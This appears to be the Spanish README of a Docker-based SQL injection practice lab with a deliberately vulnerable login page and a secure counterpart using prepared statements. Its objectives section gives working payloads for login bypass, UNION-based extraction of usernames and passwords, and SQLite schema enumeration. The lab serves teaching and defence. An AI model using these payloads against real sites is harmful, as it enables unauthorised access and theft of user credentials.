# CTF SQL Injection (Login)

Este es un entorno de práctica para entender y explotar vulnerabilidades de SQL Injection.

## Estructura del Proyecto

- `index.php`: Página de inicio.
- `db.php`: Configuración de la base de datos SQLite con múltiples usuarios de prueba.
- `login_vulnerable.php`: Implementación vulnerable que permite tanto Bypass como UNION-based SQLi.
- `login_seguro.php`: Implementación segura usando Sentencias Preparadas.

## Cómo ejecutar con Docker

```bash
docker-compose up -d --build
```

Accede en `http://localhost:8000`.

## Objetivos y Payloads

### 1. Bypass de Login (Entrar como admin)
En `login_vulnerable.php`, usa en el campo **Usuario**:
`admin' --`

### 2. UNION-based SQLi (Extraer datos)
En `login_vulnerable.php`, usa en el campo **Usuario**:
`' UNION SELECT id, username, password FROM users --`

Esto mostrará una tabla con todos los registros de la base de datos, incluyendo la FLAG.

### 3. Enumeración de Tablas (SQLite)
`' UNION SELECT 1, name, sql FROM sqlite_master --`

## Prevención
Consulta `login_seguro.php` para ver cómo el uso de **Prepared Statements** evita que estos ataques funcionen al separar los datos de la lógica de la consulta.
